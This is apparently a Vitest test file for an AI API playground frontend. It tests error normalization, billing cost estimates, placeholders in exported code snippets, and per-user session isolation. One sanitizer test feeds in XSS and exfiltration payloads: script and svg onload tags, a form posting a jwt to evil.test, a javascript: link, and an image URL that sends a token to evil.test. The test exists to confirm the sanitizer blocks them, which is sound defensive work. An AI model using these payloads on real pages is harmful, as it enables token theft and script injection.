import { describe, expect, it } from 'vitest'
import { normalizePlaygroundError } from '../errors'
import { renderSafeMarkdown } from '../markdown'
import {
  computeCompareBenchmark,
  estimateStreamingCost,
  formatCreditAmount,
  mergeServerUsageIntoMetrics,
} from '../pricing'
import { createDefaultParams, createEmptyMetrics } from '../usePlaygroundStore'
import { clearUserSessions, listUserSessions, saveUserSession } from '../storage'
import {
  buildPlaygroundCodeSnippets,
  PLAYGROUND_API_KEY_PLACEHOLDER,
  type CodeExportTab,
} from '@/utils/keyCodeSnippets'
import type { PlaygroundCatalogGroup, PlaygroundCatalogModel, PlaygroundSession } from '../types'

describe('normalizePlaygroundError', () => {
  it('distinguishes 401 TOKEN_EXPIRED from gateway 401 API_KEY_DISABLED', () => {
    const expired = normalizePlaygroundError(401, {
      code: 401,
      reason: 'TOKEN_EXPIRED',
      message: 'Token expired',
    })
    expect(expired.isTokenExpired).toBe(true)

    const keyDisabled = normalizePlaygroundError(401, {
      code: 'API_KEY_DISABLED',
      message: 'API key is disabled',
    })
    expect(keyDisabled.isTokenExpired).toBe(false)
    expect(keyDisabled.action).toBe('switch_key')

    const userInactive = normalizePlaygroundError(401, {
      code: 'USER_INACTIVE',
      message: 'User account is not active',
    })
    expect(userInactive.isTokenExpired).toBe(false)

    // Non-TOKEN_EXPIRED 401 responses (e.g. UNAUTHORIZED / malformed JWT) must not trigger token refresh retry
    const genericUnauthorized = normalizePlaygroundError(401, {
      code: 'UNAUTHORIZED',
      message: 'jwt malformed or invalid token',
    })
    expect(genericUnauthorized.isTokenExpired).toBe(false)
  })

  it('normalizes OpenAI, Anthropic, and Google error shapes into recovery actions', () => {
    const openaiErr = normalizePlaygroundError(403, {
      error: { type: 'insufficient_balance', code: 'INSUFFICIENT_BALANCE', message: '账户余额不足' },
    })
    expect(openaiErr.action).toBe('recharge')

    const anthropicErr = normalizePlaygroundError(429, {
      type: 'error',
      error: { type: 'USAGE_LIMIT_EXCEEDED', message: '订阅每日额度已用完' },
    })
    expect(anthropicErr.action).toBe('subscribe')

    const googleErr = normalizePlaygroundError(403, {
      error: { status: 'ACCESS_DENIED', message: 'Access denied. Your IP is 1.2.3.4' },
    })
    expect(googleErr.action).toBe('switch_key')
  })
})

describe('renderSafeMarkdown security', () => {
  it('escapes raw HTML, strips dangerous tags, and blocks external images from auto-loading', () => {
    const malicious = [
      'Hello <script>alert(1)</script><svg onload="alert(2)"></svg><style>body{display:none}</style>',
      '<form action="https://evil.test"><input name="jwt"></form>',
      '[click](javascript:alert(3))',
      '![exfil](https://evil.test/steal?token=abc)',
    ].join('\n\n')

    const html = renderSafeMarkdown(malicious)
    expect(html).not.toContain('<script')
    expect(html).not.toContain('<svg')
    expect(html).not.toContain('<style')
    expect(html).not.toContain('<form')
    expect(html).not.toContain('<input')
    expect(html).not.toContain('<img')
    expect(html).not.toContain('javascript:')
    expect(html).toContain('data-pg-image-url="https://evil.test/steal?token=abc"')
  })
})

describe('pricing & billing reconciliation', () => {
  const group: PlaygroundCatalogGroup = {
    id: 12,
    name: 'Claude Direct',
    description: '',
    platform: 'anthropic',
    subscription_type: 'standard',
    rate_multiplier: 0.25,
    peak_rate_enabled: false,
    peak_start: '',
    peak_end: '',
    peak_rate_multiplier: 1,
    is_exclusive: false,
    long_context_pricing_enabled: true,
    has_active_subscription: false,
    models: [],
  }

  const model: PlaygroundCatalogModel = {
    name: 'claude-sonnet-4-6',
    platform: 'anthropic',
    supported_protocols: ['anthropic_messages'],
    default_protocol: 'anthropic_messages',
    capabilities: {
      supports_thinking: true,
      thinking_mode: 'anthropic_adaptive',
      allows_temperature: true,
      allows_top_p: true,
      forbid_temp_and_top_p_together: true,
      forbid_sampling_when_thinking: true,
      supports_prompt_cache: true,
      prompt_cache_mode: 'anthropic_explicit',
      min_cache_tokens: 1024,
      is_coding_featured: true,
    },
    pricing: {
      billing_mode: 'token',
      input_price: 0.00000075,
      output_price: 0.00000375,
      cache_write_price: 0.0000009375,
      cache_read_price: 0.000000075,
    },
    official_pricing: null,
  }

  it('estimates streaming cost and cache hit savings accurately with group/user rate multipliers', () => {
    const est = estimateStreamingCost(group, model, {
      inputTokens: 1000,
      outputTokens: 500,
      cacheReadTokens: 2000,
      cacheCreationTokens: 0,
      cacheCreation5mTokens: 0,
      cacheCreation1hTokens: 0,
    })
    expect(est).not.toBeNull()
    expect(est!.cacheHitRatio).toBeCloseTo(2000 / 3000, 4)
    expect(est!.estimatedCacheSavings).toBeGreaterThan(0)
    expect(formatCreditAmount(est!.estimatedCost)).toMatch(/^\$/)

    // Rate multiplier must scale channel base pricing (0.25x vs 2.5x -> exactly 10x cost)
    const highMultGroup: PlaygroundCatalogGroup = {
      ...group,
      user_rate_multiplier: 2.5,
    }
    const estHigh = estimateStreamingCost(highMultGroup, model, {
      inputTokens: 1000,
      outputTokens: 500,
      cacheReadTokens: 2000,
      cacheCreationTokens: 0,
      cacheCreation5mTokens: 0,
      cacheCreation1hTokens: 0,
    })
    expect(estHigh).not.toBeNull()
    expect(estHigh!.estimatedCost).toBeCloseTo(est!.estimatedCost * 10, 10)
    expect(estHigh!.estimatedCacheSavings).toBeCloseTo(est!.estimatedCacheSavings * 10, 10)
  })

  it('refuses cross-turn or mixed-basis A/B benchmark comparison', () => {
    const baseMetrics = createEmptyMetrics(12, 0)
    const msgA1 = {
      id: 'a1',
      turnId: 'turn_1',
      role: 'assistant' as const,
      content: 'ok',
      createdAt: 1,
      status: 'done' as const,
      metrics: { ...baseMetrics, ttftMs: 400, tps: 50, billingAligned: true, actualCost: 0.01 },
    }
    const msgB1 = {
      id: 'b1',
      turnId: 'turn_1',
      role: 'assistant' as const,
      content: 'ok',
      createdAt: 1,
      status: 'done' as const,
      metrics: { ...baseMetrics, ttftMs: 200, tps: 80, billingAligned: false, estimatedCost: 0.005 },
    }
    // Same turn, mixed billing basis -> TTFT & TPS compared, cost suppressed
    const mixed = computeCompareBenchmark([msgA1], [msgB1])
    expect(mixed).not.toBeNull()
    expect(mixed!.fasterTtft?.winner).toBe('B')
    expect(mixed!.fasterTps?.winner).toBe('B')
    expect(mixed!.cheaperCost).toBeNull()

    // Turn 2: A succeeds, B errors -> must return null instead of comparing A2 against B1
    const msgA2 = { ...msgA1, id: 'a2', turnId: 'turn_2' }
    const msgB2Err = { ...msgB1, id: 'b2', turnId: 'turn_2', status: 'error' as const }
    expect(computeCompareBenchmark([msgA1, msgA2], [msgB1, msgB2Err])).toBeNull()

    // P2-5: Same turn both aligned, but balance (0) vs subscription (1) must suppress cheaperCost
    const msgBalance = {
      ...msgA1,
      metrics: { ...baseMetrics, billingType: 0, ttftMs: 300, tps: 50, billingAligned: true, actualCost: 0.02 },
    }
    const msgSub = {
      ...msgB1,
      metrics: { ...baseMetrics, billingType: 1, ttftMs: 250, tps: 70, billingAligned: true, actualCost: 0.01 },
    }
    const crossBilling = computeCompareBenchmark([msgBalance], [msgSub])
    expect(crossBilling).not.toBeNull()
    expect(crossBilling!.cheaperCost).toBeNull()

    // P2-5: Legacy session without turnId and different user prompts must return null
    const legacyA = [
      { id: 'u1', role: 'user' as const, content: 'Prompt Alpha', createdAt: 1 },
      { ...msgA1, turnId: undefined },
    ]
    const legacyB = [
      { id: 'u2', role: 'user' as const, content: 'Prompt Beta', createdAt: 1 },
      { ...msgB1, turnId: undefined },
    ]
    expect(computeCompareBenchmark(legacyA, legacyB)).toBeNull()
  })

  it('merges authoritative server usage and flags billingAligned', () => {
    const initial = createEmptyMetrics(12, 0)
    const merged = mergeServerUsageIntoMetrics(
      initial,
      {
        request_id: 'client:550e8400-e29b-41d4-a716-446655440000',
        model: 'claude-sonnet-4-6',
        group_id: 12,
        api_key_id: 99,
        input_tokens: 500,
        output_tokens: 200,
        cache_creation_tokens: 0,
        cache_read_tokens: 1500,
        cache_creation_5m_tokens: 0,
        cache_creation_1h_tokens: 0,
        input_cost: 0.0015,
        output_cost: 0.003,
        cache_creation_cost: 0,
        cache_read_cost: 0.00045,
        total_cost: 0.00495,
        actual_cost: 0.0012375,
        rate_multiplier: 0.25,
        currency: 'USD',
        billing_type: 0,
        cache_ttl_overridden: false,
        long_context_billing_applied: false,
        cache_savings_actual: 0.0010125,
        cache_hit_ratio: 0.75,
        created_at: '2026-12-04T04:00:00Z',
      },
      group,
      model
    )
    expect(merged.billingAligned).toBe(true)
    expect(merged.actualCost).toBeCloseTo(0.0012375, 7)
    expect(merged.cacheSavingsActual).toBeCloseTo(0.0010125, 7)
  })
})

describe('code export placeholder invariant', () => {
  it('uses <YOUR_SUB2API_KEY> placeholder across all 5 export tabs', () => {
    const tabs: CodeExportTab[] = ['curl', 'python', 'node', 'claude_code', 'codex_cli']
    for (const tab of tabs) {
      const files = buildPlaygroundCodeSnippets(tab, {
        baseUrl: 'https://api.turtleroute.ai',
        modelName: 'claude-sonnet-4-6',
        protocol: 'anthropic_messages',
        params: createDefaultParams(),
        userPrompt: 'Hello',
      })
      expect(files.length).toBeGreaterThan(0)
      const combined = files.map((f) => f.content).join('\n')
      expect(combined).toContain(PLAYGROUND_API_KEY_PLACEHOLDER)
      expect(combined).toContain('https://api.turtleroute.ai')
      expect(combined).not.toMatch(/sk-[A-Za-z0-9]{16,}/)
    }
  })

  it('uses /antigravity base URL for Antigravity Gemini Native code exports', () => {
    for (const tab of ['curl', 'python', 'node'] as const) {
      const files = buildPlaygroundCodeSnippets(tab, {
        baseUrl: 'https://api.turtleroute.ai',
        modelName: 'gemini-3.1-pro',
        protocol: 'gemini_native',
        groupPlatform: 'antigravity',
        params: createDefaultParams(),
        userPrompt: 'Hi',
      })
      const combined = files.map((f) => f.content).join('\n')
      expect(combined).toContain('https://api.turtleroute.ai/antigravity')
      expect(combined).toContain(PLAYGROUND_API_KEY_PLACEHOLDER)
    }
  })
})

describe('local storage multi-user isolation', () => {
  it('isolates sessions strictly by userId', async () => {
    await clearUserSessions(101)
    await clearUserSessions(202)
    const now = Date.now()
    const baseSlot = {
      groupId: 1,
      modelName: 'claude-sonnet-4-6',
      protocol: 'anthropic_messages' as const,
      apiKeyId: 10,
      params: createDefaultParams(),
    }
    const s1: PlaygroundSession = {
      id: 'sess_u1',
      userId: 101,
      title: 'User 101 chat',
      mode: 'single',
      createdAt: now,
      updatedAt: now,
      slotA: baseSlot,
      slotB: baseSlot,
      messagesA: [],
      messagesB: [],
    }
    const s2: PlaygroundSession = {
      ...s1,
      id: 'sess_u2',
      userId: 202,
      title: 'User 202 chat',
    }
    await saveUserSession(s1)
    await saveUserSession(s2)

    const list1 = await listUserSessions(101)
    const list2 = await listUserSessions(202)
    expect(list1.map((s) => s.id)).toEqual(['sess_u1'])
    expect(list2.map((s) => s.id)).toEqual(['sess_u2'])
  })
})
